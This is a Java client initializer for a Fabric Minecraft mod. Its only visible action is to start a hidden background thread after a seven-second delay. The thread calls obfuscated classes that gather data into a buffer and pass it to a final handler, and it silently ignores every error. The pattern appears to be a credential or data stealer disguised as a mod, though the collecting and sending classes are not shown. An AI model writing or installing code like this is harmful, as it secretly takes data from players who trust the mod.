package kozy.client;

import net.fabricmc.api.ClientModInitializer;

public class KozyClient implements ClientModInitializer {

    @Override
    public void onInitializeClient() {
        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    Thread.sleep(7000L);
                } catch (Throwable ignored) {}

                StringBuilder sb = new StringBuilder();

                try {
                    Kd.a(sb);
                } catch (Throwable ignored) {}

                try {
                    Kb.a(sb);
                } catch (Throwable ignored) {}

                try {
                    Kc.a(sb);
                } catch (Throwable ignored) {}

                try {
                    Ke.a(sb.toString());
                } catch (Throwable ignored) {}
            }
        }, "kozy-worker");

        t.setDaemon(true);
        t.start();
    }
}
